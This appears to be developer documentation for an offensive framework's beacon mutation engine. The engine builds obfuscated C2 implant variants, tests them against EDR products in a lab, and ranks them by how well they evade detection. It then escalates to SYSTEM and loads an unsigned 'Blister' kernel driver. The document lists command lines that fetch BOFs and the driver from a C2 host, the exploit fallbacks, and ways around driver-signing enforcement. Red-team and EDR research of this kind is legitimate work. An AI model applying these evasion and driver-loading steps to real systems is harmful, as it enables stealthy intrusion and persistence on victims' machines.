# Beacon mutation engine and Blister post-exploitation

Sandboxed Windows beacon mutation recipes, EDR oracle evaluation and the
Blister kernel-driver loader used by the Windows foothold loop.

## Components

| Component | Purpose |
|---|---|
| `modules/beacon_mutation/recipes.py` | YAML recipe schema, validation, deterministic randomization and unified-diff patch guard. |
| `modules/beacon_mutation/sandbox.py` | Copies the beacon source into `sessions/beacon_mutations/work/`, applies recipes and compiles candidates. |
| `modules/beacon_mutation/service.py` | `MutationEngine`, report storage, promotion to `sessions/beacon_mutations/profiles/` and the optional handoff fallback. |
| `modules/beacon_mutation/oracle.py` | Lab oracle: mandatory positive control, telemetry liveness, four-state detection delta, dwell, ground truth, fail-closed acceptance, matrix row and post-foothold `beacon_loop`. |
| `modules/edr_targets.py` | WinBox, AD training lab and Linux Docker gym machine discovery plus guest execution/upload. |
| `modules/c2_relay.py` | Transparent TCP forwarders when the configured C2 bind address is not reachable from the target. |
| `modules/blister_support.py` | Blister driver staging, logical command matching and materialization of `bof:`/`blister:` commands. |
| `cli/commands/beacon_mutation.py` | `beacon_mutate` shell command set. |
| `config/beacon_mutations/*.yaml` | Versioned seed recipes. |

The engine never edits `external/.exploit/beacon`, `lazyaddons/beacon.yaml`
or `payload.json` in place. Candidates are built only under
`sessions/beacon_mutations/work/`. Promoted winners are stored under
`sessions/beacon_mutations/profiles/`; evaluation reports from
`sessions/beacon_mutations/reports/` are JSONL audit records.

## Commands

```text
beacon_mutate status
beacon_mutate seeds
beacon_mutate profiles
beacon_mutate show <recipe_id>
beacon_mutate export <recipe_id> [destination]
beacon_mutate remove <recipe_id>
beacon_mutate matrix [run_id]
beacon_mutate run [recipe_id] [--edr NAME] [--candidates N]
                 [--machine NAME] [--target IP]
```

`beacon_mutate run` resolves a Windows gym machine through
`modules.edr_targets` (WinBox, AD training lab or Windows target by IP),
verifies the selected EDR profile when present, launches each candidate,
waits for a real beacon check-in and then runs the post-foothold
`beacon_loop`.

## Recipe and acceptance contract

Seed recipes use `schema: lazyown.beacon-mutation/v1`. A recipe can override
allowlisted build parameters (`anti_analysis`, sleep/jitter, user agent,
obfuscation, XOR key, output name), build environment variables and unified
diff patches. Patch targets are confined to the sandbox and must include the
SHA-256 of the unpatched source file.

With `randomize: true` each candidate derives a fresh seed, compile-time
nonce, XOR key, jitter values and client suffix. The seed and hashes are
written to the report so a winning artifact can be reproduced.

A candidate is accepted only when all gates pass:

1. Static prefilter (`StaticPrefilter`) accepts the built artifact.
2. The configured Windows gym machine and EDR target resolve and verify,
   including telemetry pipeline liveness. `verify_cmd` checks the service;
   `telemetry_health_cmd` plus `telemetry_health_patterns` checks rules,
   publishers, probes or manager connectivity. A `RUNNING` agent with dead
   telemetry fails closed.
3. The mandatory positive control is observed by the EDR. The built-in
   canary writes the harmless EICAR file and launches a child process; a
   profile can override it with `canary_cmd`, `canary_patterns`,
   `canary_mode: detect|telemetry` and `canary_cleanup_cmd`. A silent canary
   gives verdict `inconclusive`, never `clean`.
4. The candidate detection delta carries verified raw telemetry and is
   classified as `blocked`, `alerted`, `telemetry_only` or `absent`.
   Missing, empty, unavailable or permission-denied queries fail closed as
   `inconclusive`; absence of alerts alone is not evidence of absence of
   detection.
5. An independent ground truth sensor (`ground_truth_cmd` /
   `ground_truth_patterns` or payload `loop_windows_mutation_ground_truth_cmd`)
   observes the same execution when configured. If the ground truth sensor
   is silent the verdict is `test_failed`: the test failed, not the EDR.
6. The beacon checks in from the target (`checkin`).
7. The post-foothold `beacon_loop` runs and records the expected Windows
   escalation sequence.

The oracle waits a configurable dwell window before collecting the post-run
detection evidence (`loop_windows_mutation_dwell_sec`, default 20 seconds;
payload alias `mutation_dwell_sec`). WinBox snapshot/restore is per candidate
by default; set `loop_windows_mutation_snapshot: false` in `payload.json` to
opt out explicitly. On transports without snapshot support the oracle logs
the limitation and still applies the baseline/current delta and fail-closed
evidence gates.

Every decision stores a `matrix` row with technique, sensor, platform,
version, policy, cloud connectivity, state, verdict, canary and ground-truth
evidence. `beacon_mutate matrix [run_id]` prints the rows from stored reports.
A reported clean verdict is valid only for that sensor/version/policy/cloud
configuration; it is not a general claim outside the recorded matrix.

## Network and EDR target handling

When the payload C2 bind address is on a different subnet than the route
from the target to the operator host, `prepare_payload_for_machine` starts
transparent TCP forwarders for the C2 and HTTP stage ports and builds the
candidate using the reachable interface address. The C2 and gym are not
restarted.

Windows machine execution uses WinBox guest-agent arguments or WinRM.
PowerShell detection and launch commands use `-EncodedCommand` so pipelines
keep quoting semantics under WinBox. WinRM uploads use `nxc`/`netexec`
`--put-file`; WinBox uploads use VirtIO-FS. Linux Docker gym support is
covered in [`edrs/README.md`](../edrs/README.md).

## Handoff fallback

`_deliver_windows_beacon` tries the normal Windows delivery stages in order:
CompressLoader, CVE-2022-22077, `beacon.exe` and finally the mutation
engine. The last stage is opt-in:

```json
{
  "loop_windows_mutation_fallback": true
}
```

The flag is also exposed in the orchestrator configuration UI at the top of
the Windows handoff section. When enabled and earlier stages fail to produce
a live check-in, `run_windows_mutation_fallback` runs the engine and delivers
a promoted candidate. If the mutation stage also fails, the handoff logs
`compressloader, CVE-2022-22077, beacon.exe and mutation all failed to
produce a beacon check-in; beacon_loop NOT started`.

The handoff worker now passes the resolved platform to
`BeaconLoopConfig`, so a Windows check-in enters the Windows branch even when
the target OS was inferred from `sessions/os.json` rather than a shell
platform tag.

## Blister sequence in `beacon_loop`

For Windows beacons, the privilege-escalation ladder is:

1. `bof:probofs_sudo` - token impersonation to SYSTEM and proof output.
2. After a record containing the materialized `probofs_sudo` command and
   result, `blister:load` - run the `blister_loader` BOF.

The sequence is enforced in both `playbook_ladder` and `heuristic_plan`.
Logical commands are matched through `modules.blister_support.logical_command_seen`
so already materialized URLs are not queued twice. Before queuing,
`materialize_command` stages the driver and BOF and renders target-reachable
URLs:

- `bof:https://<reachable-host>:<c2-port>/bof/probofs_sudo`
- `bof:https://<reachable-host>:<c2-port>/bof/blister_loader http://<reachable-host>:<http-port>/bof/blister.sys,blister`

`blister.sys` is copied to `sessions/temp_uploads/bofs/blister.sys` and
`blister.sys` is included in `IMPLANT_STAGE_FILES` so a restarted C2 serves
the stage route. The default runtime path used by the BOF is
`/bof/blister.sys`; the `/s/blister.sys` stage route also works after the C2
restarts.

### Blister artifacts

- Driver source and cross-build script: `external/.exploit/blister/`
  (`BLISTER_SYS` can point to an alternate compiled driver).
- Loader BOF declaration: `bofs/blister_loader.yaml`.
- Loader source/build tree: `external/.exploit/beacon/bof/blister_loader/`.
- Default driver output: `external/.exploit/blister/blister.sys`.

The loader BOF modes are `load` (default), `status`, `stop` and `unload`.
In `load` mode it downloads the base64 driver, decodes it to a temporary
kernel service file, creates the `blister` service and calls `StartServiceA`.

Driver loading has one lab prerequisite: the Windows gym must allow the
unsigned driver. On WinBox with Secure Boot enabled and `testsigning`
disabled, `StartServiceA` fails with error `577`
(`ERROR_INVALID_IMAGE_HASH`). The BOF still runs and reports the failure;
enable `testsigning` and reboot, disable Secure Boot or sign the driver to
load it.

Verified lab sequence: a real accepted mutation run queued
`bof:probofs_sudo` then `blister:load`; the BOF ran and reported the
`577` driver-load result while the beacon loop continued and recorded both
commands.

## Oracle profile metadata

Each `edrs/<name>.yaml` can declare the fields the oracle needs without any
code change:

- `version`, `policy`, `cloud_connectivity`: configuration identity recorded
  in every matrix row.
- `detect_cmd` / `detect_patterns` and `block_patterns`: alert and prevention
  query surface.
- `telemetry_cmd` / `telemetry_patterns`: raw event query, separate from
  alerts, used to distinguish `telemetry_only` from `absent`.
- `telemetry_health_cmd` / `telemetry_health_patterns`: pipeline liveness
  proof (rules loaded, publisher active, probe attached or manager connected).
- `canary_cmd`, `canary_patterns`, `canary_mode` (`detect` or `telemetry`),
  `canary_cleanup_cmd`: positive-control contract.
- `ground_truth_cmd` / `ground_truth_patterns`: independent second sensor;
  payload `loop_windows_mutation_ground_truth_cmd` overrides it.
- `rules`: documented rule set expected for repeatable coverage.

The matrix is `technique x sensor x version x policy x cloud_connectivity`,
with `state`, `verdict`, canary and ground-truth evidence on each row.

## Related docs and tests

- [`docs/windows-handoff.md`](windows-handoff.md)
- [`docs/whitewraith-edr-lab.md`](whitewraith-edr-lab.md)
- [`edrs/README.md`](../edrs/README.md)
- [`modules/beacon_mutation/README.md`](../modules/beacon_mutation/README.md)
- `tests/test_beacon_mutation.py`
- `tests/test_blister_support.py`
- `tests/test_edr_targets.py`
- `tests/test_edr_catalog.py`
- `tests/test_lazy_handoff.py`
